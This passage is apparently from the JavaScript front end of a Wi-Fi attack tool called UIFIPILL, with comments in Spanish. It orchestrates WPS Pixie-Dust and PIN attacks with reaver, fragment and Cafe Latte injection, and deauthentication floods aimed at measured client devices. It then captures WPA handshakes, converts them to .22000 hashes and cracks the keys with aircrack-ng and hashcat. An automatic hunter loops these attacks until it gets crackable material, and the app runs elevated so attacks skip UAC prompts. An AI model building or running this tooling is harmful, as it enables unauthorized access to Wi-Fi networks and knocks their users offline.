    if (!ownsLock) setAttackRunning(false);
  }
}

// ── Tools detection ─────────────────────────────────────────────────────────
window.checkToolsStatus = async function () {
  const body = $('tools-status-body');
  if (!body) return;
  body.innerHTML = '<p style="font-size:11.5px;color:var(--muted)">Escaneando binarios…</p>';

  try {
    const result = await window.__invoke('detect_tools');
    const tools = result?.tools || [];
    const ready = result?.ready_count || 0;
    const total  = result?.total || tools.length;

    if (tools.length === 0) {
      body.innerHTML = '<p style="font-size:11.5px;color:var(--red)">No se pudo consultar el estado de herramientas.</p>';
      return;
    }

    let html = '';
    for (const t of tools) {
      const dotClass = t.found ? 'ok' : 'miss';
      const name     = t.found ? t.name : `${t.name}`;
      const path     = t.found ? t.full_path : t.install_hint || 'no encontrado';
      const ver      = t.version;
      html += `<div class="tool-row">
        <span class="tool-dot ${dotClass}"></span>
        <span class="tool-name">${esc(t.name)}</span>
        <span class="tool-path" title="${esc(path)}">${esc(path)}</span>
        <span class="tool-ver">${esc(ver)}</span>
      </div>`;
    }

    const summary = `<p style="font-size:11px;color:${ready === total ? 'var(--green)' : 'var(--orange)'};margin-top:4px">
      ${ready}/${total} herramientas listas ${ready === total ? '✅' : '⚠️ algunas faltan'}
    </p>`;

    let linuxHtml = '';
    try {
      const lt = await window.__invoke('linux_tools_check');
      if (lt) {
        const items = [['reaver', lt.reaver], ['bully', lt.bully], ['pixiewps', lt.pixiewps], ['wash', lt.wash], ['airodump-ng', lt.airodump_ng], ['iw', lt.iw]];
        linuxHtml = '<div style="margin-top:8px;font-size:11px;color:var(--muted)"><b>Linux (WSL ' + esc((window._appConfig && window._appConfig.linux && window._appConfig.linux.distro) || 'uifipill-wps') + ')</b></div>';
        for (const [name, ok] of items) {
          linuxHtml += `<div class="tool-row"><span class="tool-dot ${ok ? 'ok' : 'miss'}"></span><span class="tool-name">${esc(name)}</span><span class="tool-path">${ok ? 'instalado en WSL' : 'falta en WSL (instálalo en la distro Linux)'}</span><span class="tool-ver">${ok ? 'OK' : '—'}</span></div>`;
        }
        if (lt.message) linuxHtml += `<p style="font-size:11px;color:${items.every(([,ok])=>ok)?'var(--green)':'var(--orange)'};margin-top:4px">${esc(lt.message)}</p>`;
      }
    } catch (e) {
      linuxHtml = `<p style="font-size:11px;color:var(--muted);margin-top:6px">Linux tools: no comprobado (${esc(String(e))})</p>`;
    }

    body.innerHTML = html + summary + linuxHtml;
    log(`Detectadas ${ready}/${total} herramientas listas.${ready < total ? ' Instala las faltantes con los hints mostrados.' : ''}`, ready < total ? 'warn' : 'ok');
  } catch (err) {
    body.innerHTML = `<p style="font-size:11.5px;color:var(--red)">Error consultando herramientas: ${esc(err)}</p>`;
    log(`[detect_tools] ERROR: ${err}`, 'error');
  }
};

window.findTool = async function (name) {
  if (!name) return;
  log(`>>> Buscando herramienta: ${name}`, 'info');
  try {
    const result = await window.__invoke('find_tool_cmd', { name });
    log(result.success ? `✅ ${result.output}` : `❌ ${result.output}`, result.success ? 'ok' : 'error');
  } catch (err) {
    log(`[find_tool] FATAL: ${err}`, 'error');
  }
};

// ── Interface status handler ──────────────────────────────────────────────────
window.doIfaceStatus = async function () {
  log('Obteniendo información del adaptador…', 'info');
  try {
    const result = await window.__invoke('wifi_interface_status');
    log(result?.output || JSON.stringify(result), 'info');
  } catch (err) {
    log(`[wifi_interface_status] ERROR: ${err}`, 'error');
  }
};

// ── List processes handler ────────────────────────────────────────────────────
window.doListProcs = async function () {
  log('Listando procesos de ataque…', 'info');
  try {
    const result = await window.__invoke('list_attack_processes');
    const out = result?.output || JSON.stringify(result) || 'No hay procesos activos.';
    log(out, 'info');
  } catch (err) {
    log(`[list_attack_processes] ERROR: ${err}`, 'error');
  }
};

window.doCleanup = async function () {
  const bssid = getSelectedBssid();
  log('Limpiando temporales de captura…', 'info');
  try {
    const result = await window.__invoke('cleanup_temp_files', { bssid: bssid || undefined, keepResults: true });
    if (result) {
      log(`Limpieza completada: ${result.deleted.length} eliminados, ${result.kept.length} conservados.`, 'ok');
      if (result.errors.length) log('Errores: ' + result.errors.join('; '), 'warn');
    }
  } catch (err) {
    log('[cleanup] FATAL: ' + err, 'error');
  }
};

// ── Init ─────────────────────────────────────────────────────────────────────
// La versión que pinta la UI sale SIEMPRE del binario en ejecución (fuente
// única real), no de un literal en el HTML. El HTML ya trae la versión
// inyectada en build (vite.config.ts) como respaldo para el navegador/dev.
window.syncAppVersion = async function () {
  try {
    const v = await getVersion();
    if (!v) return;
    const badge = document.getElementById('app-version');
    if (badge) badge.textContent = 'v' + v;
    const brand = document.getElementById('brand-version');
    if (brand) brand.textContent = 'v' + v;
    const nav = document.getElementById('nav-version');
    if (nav) nav.textContent = 'v' + v + ' · Rust + Tauri';
    document.title = 'UIFIPILL v' + v;
    // Tauri no refleja document.title en la ventana nativa: se fija por API.
    // De paso deja la version visible en la barra de tareas (prueba en vivo).
    try { await getCurrentWindow().setTitle('UIFIPILL v' + v); } catch (e2) {}
  } catch (e) { /* dev en navegador: queda la versión inyectada en el build */ }
};
window.syncAppVersion();

window.showTab('scan');

// Auto-scan con manejo de errores - no bloquea el inicio
setTimeout(async () => {
    try {
        // 2026-12-03: arranque automático + reintentos; NO espera a que el
        // usuario pulse «Escanear».
        await window.autoScanOnStartup();
    } catch (e) {
        console.error('Auto-scan falló:', e);
    }
    try {
        await window.loadCrackAssets();
    } catch (e) {
        console.error('Crack assets falló:', e);
    }
    // E0-20 / D-07: avisar al arrancar si hashcat no tiene backend OpenCL.
    try {
        const cb = await window.__invoke('crack_backend_check');
        window._crackBackend = cb;
        if (cb && !cb.ready) log('[crack] ' + cb.message, 'warn');
    } catch (e) { console.error('Preflight crack falló:', e); }
    // UAC: la app se relanza elevada al abrir (release). Este aviso confirma
    // que la sesion ya es admin y que los ataques no volveran a pedir permiso.
    try {
        const el = await window.__invoke('is_elevated');
        window._isElevated = !!el;
        log(el
            ? '[admin] UAC concedido al arrancar: los ataques no volverán a pedir permiso en esta sesión.'
            : '[admin] sin elevación: Windows pedirá UAC al lanzar el primer ataque (o cancela el aviso al abrir).',
            el ? 'ok' : 'warn');
    } catch (e) { console.error('Comprobación de elevación falló:', e); }
    // Reanudar el cazador automático si había un objetivo guardado.
    try { window.maybeAutoHunter(); } catch (e) { console.error('Cazador:', e); }
}, 600);// AUTO-ATTACK MAESTRO
// Ejecuta todos los ataques disponibles en secuencia contra un objetivo

window.autoAttack = async function () {
  // Botón ⚡ Auto de la barra scan-attack: misma secuencia honesta que el
  // Auto-Ataque grande (solo pasos implementados; RF solo si hay TX).
  return window.startAutoAttack();
};


// QUICK ATTACK - ataque rapido directo
window.quickAttack = async function (type) {
  // Motor Linux: delega al flujo simple (captura+deauth+crack Linux).
  log(`[quick] (${type||'auto'}) → usando flujo Linux simpleAttack`, 'info');
  return window.simpleAttack();
};

window.doWpsPixieDust = async function () {
  const bssid = valOrEmpty(document.getElementById('pixie-bssid')?.value);
  const chEl = document.getElementById('pixie-chan');
  const chRaw = chEl ? valOrEmpty(chEl.value) : '';
  const channel = chRaw ? parseInt(chRaw) : selectedChannel();
  if (!bssid) { log('Especifica el BSSID del AP.', 'warn'); return; }
  if (!claimAttack(`wpspix_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  updateProgress(10, 'WPS Pixie (Linux/reaver -K 1)...');
  setAttackRunning(true, 'Linux: reaver Pixie en curso…');
  try {
    const r = await window.__invoke('linux_reaver', { bssid, channel, pin: null, pixie: true, seconds: linuxSeconds('reaverSeconds', 300) });
    if (r && r.output) logToolOutput('reaver-pixie', r.output, r.success ? 'ok' : 'info');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    log('[linux] WPS Pixie FATAL: ' + e, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

// Fragment Injection
window.doFragment = async function () {
  const bssid = valOrEmpty(document.getElementById('frag-bssid')?.value);
  const iface = valOrEmpty(document.getElementById('frag-iface')?.value) || undefined;
  if (!bssid) { log('Especifica el BSSID del AP.', 'warn'); return; }
  showProgress(true);
  return invokeAttack('fragment_inject', { bssid, iface });
};

// Cafe Latte
window.doCafeLatte = async function () {
  const bssid = valOrEmpty(document.getElementById('latte-bssid')?.value);
  const mac   = valOrEmpty(document.getElementById('latte-mac')?.value);
  const iface = valOrEmpty(document.getElementById('latte-iface')?.value) || undefined;
  if (!bssid || !mac) { log('Especifica BSSID y MAC del cliente.', 'warn'); return; }
  showProgress(true);
  return invokeAttack('cafe_latte_attack', { bssid, clientMac: mac, iface });
};

// Interactive Inject
window.doInteractive = async function () {
  const iface = valOrEmpty($('inter-iface')?.value) || undefined;
  showProgress(true);
  return invokeAttack('interactive_inject', { iface });
};

// Auto-attack maestro 8 pasos
window.startAutoAttack = async function () {
  // Motor Linux: el auto-ataque usa el flujo simple (Linux) unificado.
  log('Auto-ataque (Linux): delegando a simpleAttack…', 'warn');
  return window.simpleAttack();
};


window.clearSelection = function () {
  window._selectedBssid = '';
  window._selectedSsid = '';
  window._selectedChannel = 0;
  const b = $('attack-bssid'); if (b) b.value = '';
  const lab = $('simple-target-label'); if (lab) lab.textContent = 'Objetivo: —';
  const meta = $('simple-target-meta'); if (meta) meta.textContent = 'Selecciona una red en Escanear (clic en la fila).';
  const bar = $('scan-attack-bar'); if (bar) bar.style.display = 'none';
  try { renderRowsKeepSelection && renderRowsKeepSelection(lastNets); } catch (e) {}
};

window.simpleStop = function () {
  window._simpleStop = true;
  window._autoStop = true;
  // 1.0.153: corta de verdad captura/airplay/reaver en WSL (bandera de
  // cancelacion que sondean los scripts); antes solo se marcaba la bandera JS.
  try { window.__invoke('linux_cancel').catch(() => {}); } catch (e) {}
  try { setAttackRunning(false, 'Detenido por usuario.'); } catch (e) {}
  try { cancelCurrentAttack && cancelCurrentAttack(); } catch (e) {}
  log('[ataque] Detención solicitada.', 'warn');
};

window._resolveAttackWaiters = function () {
  const payload = { ok: false, detenido: true };
  for (const f of [..._attackWaiters]) { try { f(payload); } catch (e) {} }
};
function waitForAttack(id, timeoutMs) {
  return new Promise((resolve) => {
    let done = false;
    let un1 = null, un2 = null, timer = null;
    const finish = (payload) => {
      if (done) return; done = true;
      _attackWaiters.delete(finish);
      try { if (un1) un1(); } catch {}
      try { if (un2) un2(); } catch {}
      if (timer) clearTimeout(timer);
      resolve(payload);
    };
    _attackWaiters.add(finish);
    listen('attack-completed', (e) => {
      const p = e.payload || e || {};
      if (p.id === id) finish({ ok: true, p });
    }).then(u => { un1 = u; if (done) try { u(); } catch {} });
    listen('attack-error', (e) => {
      const p = e.payload || e || {};
      if (p.id === id) finish({ ok: false, p });
    }).then(u => { un2 = u; if (done) try { u(); } catch {} });
    if (timeoutMs) timer = setTimeout(() => finish({ ok: false, timeout: true }), timeoutMs);
  });
}

// ── Auto-caza EAPOL (opción del usuario 2026-11-27) ──────────────────────
// Checkbox #auto-hunt-toggle (marcado por defecto). Al lanzar cualquier ataque,
// el cazador queda EN BUCLE siguiendo atacando y buscando EAPOLs hasta capturar.
// Solo se para con «Detener» (o al capturar material real). Respeta M-09: NO se
// reactiva al abrir la app, solo tras un ataque iniciado por el usuario.
window._autoHunt = true;
window.setAutoHunt = function (on) {
  window._autoHunt = !!on;
  const t = $('auto-hunt-toggle'); if (t) t.checked = window._autoHunt;
  log(window._autoHunt
    ? 'Auto-caza EAPOL ACTIVADA: tras atacar, el cazador seguirá en bucle buscando EAPOL.'
    : 'Auto-caza EAPOL desactivada: el cazador no se reanudará tras el ataque.', 'warn');
};
// ── Cazador automático para AIC8800D80 (sin Npcap monitor) ──────────────────
// Con el MODO AUTOMÁTICO activado, en vez de una sola pasada, REPITE la captura
// + deauth/flood + reintento contra el objetivo en bucle hasta conseguir
// material crackeable (M1+M2 / PMKID -> .22000) o hasta «Detener». `aic_lock`
// + `_aicBusy` garantizan una sola captura AIC a la vez (un solo UAC reutilizado).
window._aicHuntActive = false;
window._aicHuntStopRequested = false;
// (startAicHunter: definido más abajo; ruta Linux-only)

// Auto-caza Linux: definición canónica al final del IIFE «motor Linux» (sobrescribe si existe).

// 1.0.109: si un result=2 anterior dejó la AIC en WinUSB, detect_adapters
// no ve NINGÚN adaptador (netsh ciego) y la ruta AIC ni se intentaba:
// Atacar moría con «sin adaptador» (medido 2026-12-11 12:18). Sin
// adaptadores visibles se intenta UNA restauración vendor (idempotente;
// fast-fail en el script si el device no está) y se re-detecta.
// (_ensureAdapterForAttack: definido en el IIFE Linux al final del archivo)

// ── Ataque simple (UI: logs + Atacar/Detener) ───────────────────────────
window.syncAttackModeUi = function () {
  const mode = String((($('attack-mode') || {}).value || 'handshake')).toLowerCase();
  const btn = $('simple-attack-btn');
  const label = $('simple-target-meta');
  const pinWrap = $('mx-pin-wrap');
  const bssid = $('attack-bssid')?.value?.trim().toUpperCase() || '';
  const net = (typeof lastNets !== 'undefined' && lastNets) ? lastNets : [];
  const wpsKnown = net.some(n => String(n.bssid || '').toUpperCase() === bssid) && wpsIsKnownActive(bssid);
  const effectiveWps = (mode === 'wps') || (wpsKnown && !wpsIsLocked(bssid));
  if (pinWrap) pinWrap.style.display = effectiveWps ? 'flex' : 'none';
  if (btn) {
    if (effectiveWps) {
      btn.textContent = '⚡ Atacar WPS (reaver)';
      btn.style.background = '#7c3aed';
      btn.style.color = '#fff';
      btn.title = 'Ataque WPS con reaver/bully (motor Linux)';
    } else {
      btn.textContent = '⚡ Atacar handshake';
      btn.style.background = '#0ea5e9';
      btn.style.color = '#fff';
      btn.title = 'Captura/crack de handshake (sin WPS)';
    }
  }
  if (label) {
    if (effectiveWps) {
      label.dataset.base = label.dataset.base || label.textContent || '';
      label.textContent = 'Red WPS: se atacará con reaver (Pixie/PIN). Puedes poner PIN manual.';
    } else if (label.dataset.base) {
      label.textContent = label.dataset.base;
    }
  }
};
document.addEventListener('DOMContentLoaded', () => { try { window.syncAttackModeUi(); } catch {} });
document.addEventListener('DOMContentLoaded', () => {
  const seg = document.getElementById('attackModeSeg');
  const sel = document.getElementById('attack-mode');
  if (!seg || !sel) return;
  const syncActive = () => { const m = String(sel.value || 'handshake').toLowerCase(); seg.querySelectorAll('.seg-btn').forEach(b => b.classList.toggle('active', b.dataset.mode === m)); };
  seg.querySelectorAll('.seg-btn').forEach(b => b.addEventListener('click', () => { sel.value = b.dataset.mode; syncActive(); window.syncAttackModeUi && window.syncAttackModeUi(); }));
  syncActive();
  window.syncAttackModeUi && window.syncAttackModeUi();
});

// 1.0.153: helpers para el flujo Auto (WPS con PIN manual + deteccion de
// clientes para deauth dirigido). Antes `wpsIsKnownActive`/`wpsIsLocked` no
// existian (typeof -> false) y la fase WPS de Auto nunca se lanzaba.
const MAC_CLIENT_RE = /^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$/;
function wpsInfoForTarget(bssid) {
  const key = String(bssid || '').toUpperCase();
  const net = (Array.isArray(lastNets) ? lastNets : []).find(
    n => String(n.bssid || '').toUpperCase() === key);
  const cached = key ? (window._wpsInfo || {})[key] : null;
  if (net) {
    if (net.wps_known) return { known: true, locked: !!net.wps_locked };
    if (net.wps_seen) return { known: false, locked: false };
  }
  if (cached && cached.wps_known) return { known: true, locked: !!cached.wps_locked };
  return { known: false, locked: false };
}
function wpsIsKnownActive(bssid) { return wpsInfoForTarget(bssid).known; }
function wpsIsLocked(bssid) { return wpsInfoForTarget(bssid).locked; }
window.wpsIsKnownActive = wpsIsKnownActive;
window.wpsIsLocked = wpsIsLocked;

function cachedClientsForTarget(bssid) {
  const key = String(bssid || '').toUpperCase();
  const out = [];
  const add = (m) => {
    const s = String(m || '').trim().toLowerCase();
    if (MAC_CLIENT_RE.test(s) && !out.includes(s)) out.push(s);
  };
  add($('mx-client')?.value);
  const cc = window._clientCounts && window._clientCounts[key];
  if (cc && Array.isArray(cc.clients)) cc.clients.forEach(add);
  return out;
}

// Devuelve una MAC cliente para deauth dirigido (o null -> broadcast):
// 1) input mx-client; 2) cache de mediciones; 3) pasada corta airodump (8 s).
async function resolveTargetClient(bssid, ch, opts = {}) {
  const key = String(bssid || '').toUpperCase();
  const input = $('mx-client');
  const manual = valOrEmpty(input?.value || '');
  if (manual) {
    if (!MAC_CLIENT_RE.test(manual)) {
      log('[clientes] MAC de cliente invalida en mx-client: ' + manual + ' (se ignora).', 'warn');
      if (input) input.value = '';
    } else {
      return manual.toLowerCase();
    }
  }
  const cached = cachedClientsForTarget(bssid);
  if (cached.length) {
    if (input) input.value = cached[0];
    log(`[clientes] cliente medido en cache: ${cached[0]} (${cached.length} disponible(s)); deauth dirigido.`, 'info');
    return cached[0];
  }
  if (opts.scanIfMissing !== false && ch && !window._simpleStop) {
    log('[clientes] sin clientes medidos; pasada corta (8 s) antes de capturar.', 'info');
    try {
      const r = await window.__invoke('linux_clients_scan', { channel: Number(ch) || 0, seconds: 8 });
      const cs = ((r && r.clients) || []).filter(
        c => String(c.bssid || '').toUpperCase() === key && MAC_CLIENT_RE.test(String(c.mac || '')));
      const macs = [];
      cs.forEach(c => {
        const m = String(c.mac || '').toLowerCase();
        if (MAC_CLIENT_RE.test(m) && !macs.includes(m)) macs.push(m);
      });
      window._clientCounts = window._clientCounts || {};
      window._clientCounts[key] = { clients: macs, seconds: 8, route: 'linux', measuredAt: Date.now() };
      try { if (typeof renderRowsKeepSelection === 'function') renderRowsKeepSelection(lastNets); } catch (e) { /* tabla */ }
      if (macs.length) {
        if (input) input.value = macs[0];
        log(`[clientes] ${macs.length} cliente(s) medidos para ${bssid}; deauth dirigido a ${macs[0]}.`, 'ok');
        return macs[0];
      }
      log('[clientes] pasada corta sin clientes visibles; se usara deauth broadcast.', 'warn');
    } catch (e) {
      log('[clientes] pasada corta fallo: ' + e + '; se usara deauth broadcast.', 'warn');
    }
  }
  return null;
}

window.simpleAttack = async function () {
  // Flujo automático (Kali-like): sin modo manual; WPS si aplica, luego handshake+crack.
  const attackMode = 'auto';
  if (window._simpleOrchestrating) {
    log('El ataque anterior aún está cerrando; se espera (máx 20 s)…', 'warn');
    const t0 = Date.now();
    while (window._simpleOrchestrating && (Date.now() - t0) < 20000) {
      await new Promise(r => setTimeout(r, 500));
    }
    if (window._simpleOrchestrating) {
      log('⚠️ Ya hay un ataque en curso; deténlo antes de lanzar otro.', 'warn');
      return;
    }
  }
  window._simpleOrchestrating = true;
  window._simpleStop = false;
  if (!claimAttack('simple_attack')) { window._simpleOrchestrating = false; return false; }
  setAttackRunning(true, 'Ataque Linux en curso…');
  // Declaradas antes del try para que el finally nunca lance ReferenceError.
  let bssid = String(getSelectedBssid() || '').trim();
  let ssid = String(targetSsid() || '').trim();
  let ch = Number(selectedChannel() || 0) || 0;
  let cracked = false;
  try { pauseHunterForAttack(); } catch (e) { /* no bloquear el ataque */ }
  const providedHash = valOrEmpty(($('ultra-hash') || {}).value || '');
  const providedPcap = valOrEmpty(($('convert-native-pcap') || {}).value || '');
  try { // Material provisto
    // Resolver objetivo si falta: reutiliza autoSelectStrongest() (misma
    // seleccion que el resto de la app, con filtro de senal conocida).
    if (!bssid) {
      try { if (typeof autoSelectStrongest === 'function') autoSelectStrongest(); } catch (e) { /* fallback abajo */ }
      bssid = String(getSelectedBssid() || '').trim();
      ssid = String(targetSsid() || ssid || '').trim();
      ch = Number(selectedChannel() || ch || 0) || 0;
    }
    if (!bssid) { log('Selecciona una red objetivo en Escanear antes de atacar.', 'warn'); return; }
    if (!ch) {
      const n = (lastNets||[]).find(x => String(x.bssid||'').toUpperCase()===String(bssid).toUpperCase());
      if (n && n.channel) ch = Number(n.channel)||0;
    }

    await ensureAppConfig();
    try {
      const st = await window.__invoke('linux_engine_status');
      if (!st || !st.ready) {
        log('[linux] Motor no listo: ' + ((st && st.message) || 'sin respuesta') + '. Comprueba WSL, USB/IP y antena.', 'error');
        if (typeof setAttackResultBanner === 'function') setAttackResultBanner('err', 'Motor Linux no disponible');
        return;
      }
      log('[linux] Motor OK: ' + ((st.interfaces || []).join(', ') || st.message || ''), 'info');
    } catch (e) {
      log('[linux] No se pudo comprobar el motor: ' + e, 'error');
      return;
    }

    // Material aportado manualmente (hash/pcap) => saltar captura.
    if (providedHash) {
      log('[ataque] Usando hash provisto: ' + providedHash, 'info');
      window._ultraHashPath = providedHash;
      markMaterialOrigin(providedHash, bssid, ssid);
    }
    if (!providedHash && providedPcap) {
      log('[ataque] Convirtiendo pcap provisto a .22000…', 'info');
      const conv = await window.__invoke('pcap_to_22000', { pcapPath: providedPcap, outPath: null, ssid: ssid || null, bssid });
      if (conv && conv.output_file && Number(conv.hashes||0) > 0) {
        window._ultraHashPath = conv.output_file;
        markMaterialOrigin(conv.output_file, bssid, ssid);
        log('[ataque] Hash listo: ' + conv.output_file + ' (' + conv.hashes + ' hashes)', 'ok');
      } else {
        log('[ataque] La conversión no produjo hashes: ' + (conv?.message || 'sin detalle'), 'warn');
      }
    }

    const pinRaw = valOrEmpty(($('mx-pin') || {}).value || '');
    const manualPin = /^\d{7,8}$/.test(pinRaw) ? pinRaw : null;
    if (pinRaw && !manualPin) log('[WPS] PIN de mx-pin invalido (7 u 8 digitos); se ignora.', 'warn');

    const runWpsSequence = async (shortPhase) => {
      const { attempts, pbcFirst } = buildLinuxWpsAttempts({ manualPin, shortPhase });
      return runLinuxWpsPhase({ bssid, ssid, ch, attempts, pbcFirst });
    };

    // WPS: si la red tiene WPS activo conocido, atacar con reaver.
    const autoReaver = window._appConfig?.linux?.autoReaver !== false;
    if (autoReaver && !providedHash && !providedPcap && !window._simpleStop) {
      if (wpsIsKnownActive(bssid) && !wpsIsLocked(bssid)) {
        log('[WPS] Red con WPS activo conocido: atacando con reaver (fase WPS).', 'info');
        const pre = await runWpsSequence(false);
        if (pre.cracked) { cracked = true; return; }
        if (window._simpleStop) return;
        log('[WPS] Fase WPS sin PSK; continúa captura handshake + crack.', 'warn');
      } else if (manualPin) {
        log('[WPS] PIN manual: fase WPS antes de handshake.', 'info');
        const pre = await runWpsSequence(true);
        if (pre.cracked) { cracked = true; return; }
        if (window._simpleStop) return;
      } else {
        log('[WPS] Sin WPS activo (o no medido/bloqueado): se va directo a captura handshake.', 'info');
      }
    }
    // Asegurar hash por captura Linux si no hay.
    // 1.0.153: cliente dirigido desde cache/pasada corta + hasta 3 rondas
    // (dirigido a cliente(s), luego broadcast) conservando el ultimo pcap.
    let hashPath = (typeof materialForTarget === 'function' ? materialForTarget(bssid, ssid) : '') || window._ultraHashPath || providedHash || '';
    if ((!hashPath || (typeof shouldDropMaterial === 'function' && shouldDropMaterial(hashPath, bssid, ssid))) && !window._simpleStop) {
      if (!ch) throw new Error('Falta canal del objetivo para capturar (rescanea).');
      // PMF gate (mejor esfuerzo, una vez antes de las rondas)
      try { if (window.checkPmfGate) await window.checkPmfGate(bssid, ch); } catch (e) { /* no bloquear */ }
      if (window._simpleStop) { log('[ataque] Detenido antes de capturar.', 'warn'); return; }
      updateProgress && updateProgress(20, 'Detectando clientes para deauth dirigido (Linux)…');
      await resolveTargetClient(bssid, ch);
      if (window._simpleStop) { log('[ataque] Detenido antes de capturar.', 'warn'); return; }
      const clients = cachedClientsForTarget(bssid);
      const secDir = captureRoundSeconds('directed', 75);
      const secBc = captureRoundSeconds('broadcast', 90);
      const secBcRetry = captureRoundSeconds('broadcastRetry', 75);
      const rounds = [];
      if (clients.length) {
        rounds.push({ client: clients[0], seconds: secDir, label: 'dirigido ' + clients[0] });
        if (clients.length > 1) rounds.push({ client: clients[1], seconds: secDir, label: 'dirigido ' + clients[1] });
        rounds.push({ client: null, seconds: secBc, label: 'broadcast' });
      } else {
        rounds.push({ client: null, seconds: secBc, label: 'broadcast' });
        rounds.push({ client: null, seconds: secBcRetry, label: 'broadcast (ronda 2)' });
        rounds.push({ client: null, seconds: secBcRetry, label: 'broadcast (ronda 3)' });
      }
      log(`[captura] (Linux) airodump-ng + deauth contra ${ssid||bssid} CH${ch}: ${rounds.length} ronda(s), ${clients.length} cliente(s) medido(s).`, 'warn');
      let lastPcap = '';
      for (let ri = 0; ri < rounds.length && !hashPath && !window._simpleStop; ri++) {
        const rd = rounds[ri];
        log(`[captura] ronda ${ri + 1}/${rounds.length}: ${rd.label} ${rd.seconds}s.`, 'info');
        updateProgress && updateProgress(25 + ri * 10, `Capturando handshake (Linux) ronda ${ri + 1}/${rounds.length}…`);
        const cap = await window.__invoke('linux_capture_pcap', {
          bssid,
          channel: ch,
          seconds: rd.seconds,
          deauthCount: 10,
          client: rd.client,
        });
        if (window._simpleStop) { log('[ataque] Detenido durante la captura.', 'warn'); break; }
        if (!cap || !cap.success || !cap.pcap_path) {
          log(`[captura] ronda ${ri + 1} sin pcap: ` + (cap?.message || 'sin detalle'), 'warn');
          continue;
        }
        lastPcap = cap.pcap_path;
        window._ultraPcapLast = lastPcap;
        const pcapInput = $('convert-native-pcap');
        if (pcapInput) pcapInput.value = lastPcap;
        log('[captura] pcap: ' + lastPcap, 'ok');
        updateProgress && updateProgress(55, 'Convirtiendo a .22000…');
        const conv = await window.__invoke('pcap_to_22000', { pcapPath: lastPcap, outPath: null, ssid: ssid || null, bssid });
        if (!conv || !conv.output_file || Number(conv.hashes||0) <= 0) {
          log(`[captura] ronda ${ri + 1} sin hashes: ` + (conv?.message || 'no se vio handshake/PMKID') + '; se reintenta.', 'warn');
          continue;
        }
        hashPath = conv.output_file;
        window._ultraHashPath = hashPath;
        markMaterialOrigin(hashPath, bssid, ssid);
        try {
          const ins = await window.__invoke('inspect_hash', { hashPath, bssid: bssid || null });
          log(`[captura] Hash: ${conv.hashes} hashes, ${ins?.passes||0} verificables.`, 'ok');
        } catch (e) {
          log(`[captura] Hash: ${conv.hashes} hashes.`, 'ok');
        }
      }
      if (!hashPath && lastPcap) {
        log(`[captura] Sin hashes tras ${rounds.length} ronda(s). Pcap conservado para diagnostico: ${lastPcap}`, 'warn');
      }
    }

    if (!hashPath) throw new Error('No hay hash .22000 para crackear.');

    const crackEngine = String((window._appConfig && window._appConfig.linux && window._appConfig.linux.crackEngine) || 'auto').toLowerCase();
    const pcapForCrack = window._ultraPcapLast || providedPcap || '';

    // Opción Kali-like: probar aircrack-ng en Linux (handshake en pcap) antes de hashcat Windows.
    if (!cracked && !window._simpleStop && crackEngine !== 'hashcat' && pcapForCrack) {
      updateProgress && updateProgress(65, 'Crack (aircrack-ng Linux).');
      log('[crack] Motor Linux: aircrack-ng (pcap=' + pcapForCrack + ')', 'info');
      try {
        const wlWin = (window.getSelectedWordlist && window.getSelectedWordlist()) || (window._appConfig?.linux?.wordlist || '');
        const wl = (wlWin && String(wlWin).trim()) ? String(wlWin).trim() : undefined;
        const crackSecs = Math.max(30, Math.min(3600, parseInt(window._appConfig?.linux?.crackSeconds, 10) || 300));
        log('[crack] aircrack-ng wordlist=' + (wl || '(auto WSL)') + ' timeout=' + crackSecs + 's', 'info');
        const cr = await window.__invoke('linux_crack_aircrack', {
          pcapPath: pcapForCrack,
          bssid,
          wordlist: wl,
          seconds: crackSecs,
        });
        if (cr && cr.output) logToolOutput('aircrack-ng', cr.output);
        if (cr && cr.wordlist) log('[crack] wordlist usada (WSL): ' + cr.wordlist, 'info');
        if (cr && cr.found && cr.password) {
          cracked = true;
          log('[crack] ✅ KEY FOUND (aircrack-ng): ' + cr.password, 'ok');
          if (typeof setAttackResultBanner === 'function') setAttackResultBanner('ok', 'Clave encontrada: ' + cr.password);
        } else {
          log('[crack] aircrack-ng: ' + ((cr && cr.message) || 'sin clave') + ' — fallback a hashcat Windows.', 'warn');
        }
      } catch (e) {
        log('[crack] aircrack-ng no disponible: ' + e + ' — fallback a hashcat Windows.', 'warn');
      }
    }

    // Fallback / PMKID: hashcat Windows (plan acotado).
    if (!cracked && !window._simpleStop) {
      updateProgress && updateProgress(72, 'Crack (hashcat Windows).');
      const planArgs = crackPlanInvokeArgs(hashPath, ssid, bssid, { bounded: true });
      const crackAttackId = 'crack_plan';
      try {
        const plan = await window.__invoke('crack_plan_preview', planArgs);
        const stageN = (plan && plan.stages && plan.stages.length) || 0;
        log('[crack] Plan hashcat: ' + (stageN ? stageN + ' etapa(s)' : (plan?.summary || 'listo')), 'info');
        currentAttackId = crackAttackId;
        const doneP = waitForAttack(crackAttackId, 5 * 60 * 1000);
        const run = await window.__invoke('crack_plan_run_bg', planArgs);
        if (!run || run.error) {
          log('[crack] No se pudo iniciar el plan: ' + (run?.message || run?.error || 'sin detalle'), 'warn');
        } else {
          const done = await doneP;
          if (done && done.timeout) {
            const drainedP = waitForAttack(crackAttackId, 60000);
            try { await window.__invoke('crack_plan_cancel'); } catch (e) { /* cancel */ }
            await drainedP;
            log('[crack] Plan cortado tras 5 min (límite de la pasada).', 'warn');
          } else {
            const p = (done && done.p) || {};
            cracked = !!p.success;
            if (cracked) {
              const m = String(p.stdout || '').match(/CRACKED:\s*([^\r\n]+)/);
              const keyLine = m ? m[1].trim() : 'Clave encontrada (ver .cracked)';
              log('[crack] ? ' + keyLine, 'ok');
              if (typeof setAttackResultBanner === 'function') setAttackResultBanner('ok', 'Clave encontrada: ' + keyLine);
            } else {
              log('[crack] Plan terminado sin clave: ' + String((p.stdout || p.message || 'sin detalle')).split('\n')[0], 'warn');
            }
          }
        }
      } catch (e) {
        log('[crack] Plan no disponible: ' + e + ' - probando crack_custom si existe.', 'warn');
        try {
          const wl = (window.getSelectedWordlist && window.getSelectedWordlist()) || undefined;
          const r = await window.__invoke('crack_custom', {
            hashFile: hashPath, attack: 0, wordlist: wl, rule: null, mask: null, session: null,
          });
          cracked = !!(r && r.success);
        } catch (e2) { log('[crack] ' + e2, 'warn'); }
      }
    }

